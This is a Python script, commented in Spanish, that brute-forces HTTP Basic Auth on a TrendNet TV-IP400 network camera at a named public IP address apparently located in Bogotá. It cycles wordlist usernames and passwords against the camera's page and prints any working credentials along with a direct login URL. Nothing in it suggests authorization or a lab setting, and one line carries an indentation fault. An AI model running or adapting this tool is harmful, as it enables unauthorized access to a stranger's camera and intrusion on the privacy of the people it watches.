"""
🔥 BRUTE FORCE HTTP BASIC AUTH - Python Implementation
Target: TrendNet TV-IP400 (186.85.10.195:80)
Usando diccionarios descargados
"""
import sys, io, time, requests
from requests.auth import HTTPBasicAuth
from datetime import datetime

sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding='utf-8')

def log(msg):
    line = f"[{datetime.now().strftime('%H:%M:%S')}] {msg}"
    print(line)
    return line

log_file = 'brute_force_results.log'
open(log_file, 'w').close()

def log_and_save(msg):
    line = log(msg)
    with open(log_file, 'a', encoding='utf-8') as f:
        f.write(line + '\n')

log_and_save("="*70)
log_and_save("🔥 HTTP BASIC AUTH BRUTE FORCE")
log_and_save("="*70)
log_and_save("Target: 186.85.10.195:80 (TrendNet TV-IP400, Bogotá)")
log_and_save("="*70 + "\n")

# Target configuration
target_url = "http://186.85.10.195/Content.htm"
timeout = 5

# Leer diccionarios
log_and_save("[1] CARGANDO DICCIONARIOS")
log_and_save("-"*70)

try:
    with open('wordlists/users.txt', 'r') as f:
        users = [line.strip() for line in f if line.strip()]
    log_and_save(f"  ✅ Usuarios cargados: {len(users)}")
except:
    users = ['admin', 'root', 'Administrator']
    log_and_save(f"  ⚠️  Usando usuarios default: {len(users)}")

try:
    with open('wordlists/passwords.txt', 'r', encoding='latin-1', errors='ignore') as f:
        passwords = [line.strip() for line in f if line.strip()]
    log_and_save(f"  ✅ Passwords cargadas: {len(passwords)}")
except:
    passwords = ['admin', 'password', '12345']
    log_and_save(f"  ⚠️  Usando passwords default: {len(passwords)}")

total_attempts = len(users) * len(passwords)
log_and_save(f"\n  📊 Total combinaciones: {total_attempts}")
log_and_save(f"  ⏱️  Estimado: ~{total_attempts * 0.5:.0f} segundos ({total_attempts * 0.5 / 60:.1f} minutos)\n")

# Comenzar brute force
log_and_save("[2] INICIANDO BRUTE FORCE")
log_and_save("="*70 + "\n")

attempt_count = 0
success = False
found_credentials = None

for user in users:
    if success:
        break
    
    log_and_save(f"👤 USUARIO: {user}")
    log_and_save("-"*70)
    
    for password in passwords:
        attempt_count += 1
        
        # Progress indicator
        progress_pct = (attempt_count / total_attempts) * 100
        log_and_save(f"  [{attempt_count}/{total_attempts}] ({progress_pct:.1f}%) Probando: {user}/{password if password else '(vacío)'}")
        
       try:
            # Intentar autenticación
            response = requests.get(
                target_url,
                auth=HTTPBasicAuth(user, password),
                timeout=timeout,
                allow_redirects=False
            )
            
            # Verificar códigos de respuesta
            if response.status_code == 200:
                log_and_save(f"")
                log_and_save("="*70)
                log_and_save("🎉 ¡CREDENCIALES ENCONTRADAS!")
                log_and_save("="*70)
                log_and_save(f"  Usuario: {user}")
                log_and_save(f"  Password: {password if password else '(vacío)'}")
                log_and_save(f"  URL: {target_url}")
                log_and_save(f"  Status Code: {response.status_code}")
                log_and_save("="*70)
                
                success = True
                found_credentials = (user, password)
                break
                
            elif response.status_code == 401:
                log_and_save(f"      ❌ Acceso denegado (401)")
                
            elif response.status_code == 403:
                log_and_save(f"      ⚠️  Prohibido (403)")
                
            else:
                log_and_save(f"      ℹ️  Status: {response.status_code}")
        
        except requests.exceptions.Timeout:
            log_and_save(f"      ⏱️  Timeout")
            
        except Exception as e:
            log_and_save(f"      ⚠️  Error: {str(e)[:50]}")
        
        # Rate limiting
        time.sleep(0.3)

# Reporte final
log_and_save("\n" + "="*70)
log_and_save("📊 REPORTE FINAL")
log_and_save("="*70)
log_and_save(f"\nIntentos totales: {attempt_count}")
log_and_save(f"Tiempo transcurrido: ~{attempt_count * 0.3:.0f} segundos")

if success:
    log_and_save(f"\n✅ ÉXITO!")
    log_and_save(f"Credenciales válidas: {found_credentials[0]}/{found_credentials[1]}")
    log_and_save(f"\n🌐 URL de acceso:")
    log_and_save(f"http://{found_credentials[0]}:{found_credentials[1]}@186.85.10.195/Content.htm")
else:
    log_and_save(f"\n❌ NO SE ENCONTRARON CREDENCIALES VÁLIDAS")
    log_and_save(f"\nPosibles razones:")
    log_and_save(f"  - Contraseña no está en el diccionario")
    log_and_save(f"  - IP/Puerto incorrecto")
    log_and_save(f"  - Firewall bloqueando")
    log_and_save(f"  - Rate limiting activado")

log_and_save(f"\n💾 Log completo: {log_file}")
log_and_save("="*70)
